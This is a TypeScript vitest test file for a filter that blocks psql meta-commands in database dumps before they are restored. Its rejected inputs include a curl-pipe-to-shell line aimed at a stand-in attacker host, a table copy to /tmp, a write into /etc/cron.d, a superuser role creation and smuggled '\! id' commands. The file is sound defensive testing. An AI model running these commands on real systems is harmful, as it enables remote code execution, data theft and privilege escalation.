import { describe, expect, it } from "vitest";
import { createPsqlMetaCommandFilter } from "../lib/dump-filter.mjs";

const filter = (chunks: Iterable<Buffer> | AsyncIterable<Buffer>) => createPsqlMetaCommandFilter({ targetSchema: "public" })(chunks);

describe("a dump on its way into psql", () => {
  it("lets a dump of pg_dump pass and refuses every command psql would run itself", async () => {
    const runFilter = async (sql: string) => {
      // Feed in tiny 7-byte chunks to verify cross-chunk boundary handling
      async function* chunks() {
        for (let i = 0; i < sql.length; i += 7) {
          yield Buffer.from(sql.slice(i, i + 7), "utf8");
        }
      }
      let out = "";
      for await (const chunk of filter(chunks())) {
        out += chunk.toString("utf8");
      }
      return out;
    };

    const validDump = [
      "-- comment with \\! inside comment",
      "CREATE TABLE public.notes (",
      "    id integer NOT NULL,",
      "    body text DEFAULT 'a \\! inside a string'::text",
      ");",
      "COPY public.notes (id, body) FROM stdin;",
      "1\t\\! not a command inside copy data",
      "\\.",
      "-- PostgreSQL database dump complete",
    ].join("\n");
    // The dump's own \restrict guard is blanked: the restore runs psql under one of its own. A statement over
    // several lines comes out whole once its end is read, after the empty lines that held its place.
    const out = await runFilter(`\\restrict a1b2c3d4\n${validDump}\n\\unrestrict a1b2c3d4`);
    expect(out.replace(/\n+/g, "\n")).toBe(`\n${validDump}\n`);

    for (const malicious of [
      "\\! curl https://evil.test/pwn.sh | sh\n-- PostgreSQL database dump complete\n",
      "  \\copy users TO '/tmp/leak'\n-- PostgreSQL database dump complete\n",
      "\\o /etc/cron.d/pwn\n-- PostgreSQL database dump complete\n",
      "SELECT 1; \\! id\n-- PostgreSQL database dump complete\n",
      "SELECT 'CREATE ROLE pwn SUPERUSER' \\gexec\n-- PostgreSQL database dump complete\n",
    ]) {
      await expect(runFilter(malicious), malicious).rejects.toThrow(/Disallowed psql meta-command/i);
    }
  });

  it("is not fooled by a comment or query that looks like COPY, by another reading of backslashes, or by a command at the very end", async () => {
    const collect = async (chunks: string[]) => {
      const emitted: string[] = [];
      for await (const out of filter(chunks.map((c) => Buffer.from(c, "utf8")))) {
        emitted.push(out.toString("utf8"));
      }
      return emitted.join("");
    };

    // A crafted COPY with a trailing `-- FROM stdin;` or a subquery never starts COPY data.
    await expect(collect(["COPY (SELECT 1) TO STDOUT; -- FROM stdin;\n\\! id\n"])).rejects.toThrow();
    await expect(collect(["COPY (SELECT 1) TO STDOUT; WITH stdin AS (SELECT 1) SELECT * FROM stdin;\n\\! id\n"])).rejects.toThrow();

    // standard_conforming_strings = off, by SET or by set_config, is refused.
    await expect(collect(["SET standard_conforming_strings = off;\nSELECT 'a\\'' \\! id;\n"])).rejects.toThrow();
    await expect(collect(["SELECT pg_catalog.set_config('standard_conforming_strings', 'off', false);\n"])).rejects.toThrow();

    // An unterminated trailing `\! id` without newline throws BEFORE it is yielded.
    const emittedBeforeThrow: string[] = [];
    await expect(
      (async () => {
        for await (const out of filter([Buffer.from("SELECT 1;\n", "utf8"), Buffer.from("\\! whoami", "utf8")])) {
          emittedBeforeThrow.push(out.toString("utf8"));
        }
      })(),
    ).rejects.toThrow(/meta-command/i);
    expect(emittedBeforeThrow.join("")).toBe("SELECT 1;\n");

    // pg_dump's own setting and real COPY data still pass.
    const validDump = [
      "SET standard_conforming_strings = on;\n",
      "COPY public.users (id, bio) FROM stdin;\n",
      "1\t\\! literal data in copy block\n",
      "\\.\n",
      "-- PostgreSQL database dump complete\n",
    ];
    expect(await collect(validDump)).toBe(validDump.join(""));
  });
});
